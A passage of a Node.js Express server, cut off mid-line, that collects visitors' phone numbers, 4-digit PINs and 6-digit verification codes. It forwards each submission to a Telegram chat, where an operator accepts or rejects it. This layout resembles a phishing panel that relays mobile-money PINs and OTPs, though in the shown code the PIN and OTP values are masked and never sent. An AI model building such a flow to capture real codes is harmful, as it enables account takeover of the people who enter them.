const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname)));

const sessions = new Map();

function normalizePhone(raw) {
  const digits = String(raw || "").replace(/\D/g, "");
  if (digits.length === 10 && digits.startsWith("0")) return `+263${digits.slice(1)}`;
  if (digits.length === 9) return `+263${digits}`;
  if (digits.length >= 10 && digits.length <= 15) return `+${digits}`;
  return null;
}

function makeRefCode() {
  return `REF-${Math.random().toString(36).slice(2, 6).toUpperCase()}`;
}

async function telegramApi(method, payload) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  if (!token) return null;

  const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload)
  });

  const data = await res.json();
  if (!data.ok) {
    console.error(`Telegram ${method} failed:`, data);
  }
  return data;
}

function formatApplicationCard(session, stageText, eligibilityText = "pending") {
  const pinLine = session.pinSubmitted ? "****" : "";
  const otpLine = session.codeSubmitted ? "••••••" : "";

  return (
    `🔔 *Verification Request*\n` +
    `👤 ${session.refCode}\n` +
    `📞 ${session.phone}\n` +
    `🔐 ${session.id}\n` +
    `💌 VERIFICATION MESSAGE\n` +
    `🔢 OTP: ${otpLine}\n` +
    `🖋️ PIN: ${pinLine}\n` +
    `📊 Eligibility: ${eligibilityText}\n` +
    `⚙️ Stage: ${stageText}`
  );
}

async function sendDecisionPrompt(session, stageType) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!chatId) return;

  const stageText =
    stageType === "PIN"
      ? "PIN submitted — awaiting admin decision"
      : "Verification code submitted — awaiting final decision";

  await telegramApi("sendMessage", {
    chat_id: chatId,
    text: formatApplicationCard(session, stageText, "pending"),
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [
        [
          { text: "✅ Accept", callback_data: `approve:${stageType}:${session.id}` },
          { text: "❌ Reject", callback_data: `reject:${stageType}:${session.id}` }
        ]
      ]
    }
  });
}

// Start or submit Phone + PIN
app.post("/api/submit-pin", async (req, res) => {
  const phone = normalizePhone(req.body.phone);
  const pin = String(req.body.pin || "").trim();

  if (!phone) {
    return res.status(400).json({ error: "Please enter a valid phone number." });
  }
  if (!/^\d{4}$/.test(pin)) {
    return res.status(400).json({ error: "Please enter a 4-digit PIN." });
  }

  let session = req.body.sessionId ? sessions.get(req.body.sessionId) : null;
  if (!session) {
    const id = `${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 6)}`;
    session = {
      id,
      refCode: makeRefCode(),
      phone,
      pinSubmitted: true,
      codeSubmitted: false,
      status: "PENDING_PIN"
    };
    sessions.set(id, session);
  } else {
    session.phone = phone;
    session.pinSubmitted = true;
    session.codeSubmitted = false;
    session.status = "PENDING_PIN";
  }

  await sendDecisionPrompt(session, "PIN");
  return res.json({
    sessionId: session.id,
    refCode: session.refCode,
    phone: session.phone,
    status: session.status
  });
});

// Resend verification code notification
app.post("/api/resend-code", async (req, res) => {
  const session = sessions.get(req.body.sessionId);
  if (!session) {
    return res.status(404).json({ error: "Session not found. Please start over." });
  }

  session.status = "CODE_READY";
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (chatId) {
    await telegramApi("sendMessage", {
      chat_id: chatId,
      text:
        `🔔 *New verification message requested*\n` +
        `👤 ${session.refCode}\n` +
        `📞 ${session.phone}`,
      parse_mode: "Markdown"
    });
  }

  return res.json({ ok: true, status: session.status });
});

// Submit 6-digit verification code
app.post("/api/submit-code", async (req, res) => {
  const session = sessions.get(req.body.sessionId);
  const code = String(req.body.code || "").trim();

  if (!session) {
    return res.status(404).json({ error: "Session not found. Please start over." });
  }
  if (!/^\d{6}$/.test(code)) {
    return res.status(400).json({ error: "Please enter a 6-digit verification code." });
  }

  session.codeSubmitted = true;
  session.status = "PENDING_CODE";
  await sendDecisionPrompt(session, "CODE");
  return res.json({
    sessionId: session.id,
    refCode: session.refCode,
    status: session.status
  });
});

// Poll current session status
app.get("/api/session/:id", (req, res) => {
  const session = sessions.get(req.params.id);
  if (!session) {
    return res.status(404).json({ error: "Session not found." });
  }
  return res.json({
    sessionId: session.id,
    refCode: session.refCode,
    phone: session.phone,
    status: session.status
  });
});

// Telegram button callback webhook
app.post("/api/telegram-webhook", async (req, res) => {
  const cb = req.body && req.body.callback_query;
  if (!cb) return res.sendStatus(200);

  const authorizedChatId = String(process.env.TELEGRAM_CHAT_ID || "");
  if (authorizedChatId && String(cb.message.chat.id) !== authorizedChatId) {
    await telegramApi("answerCallbackQuery", {
      callback_query_id: cb.id,
      text: "Unauthorized user.",
      show_alert: true
    });
    return res.sendStatus(200);
  }

  const [action, stageType, sessionId] = String(cb.data || "").split(":");
  const session = sessions.get(sessionId);

  if (!session) {
    await telegramApi("answerCallbackQuery", {
      callback_query_id: cb.id,
      text: "Session expired or server restarted.",
      show_alert: true
    });
    return res.sendStatus(200);
  }

  let alertToast = "";
  let stageSummary = "";
  let eligibilitySummary = "pending";

  if (stageType === "PIN") {
    if (action ===
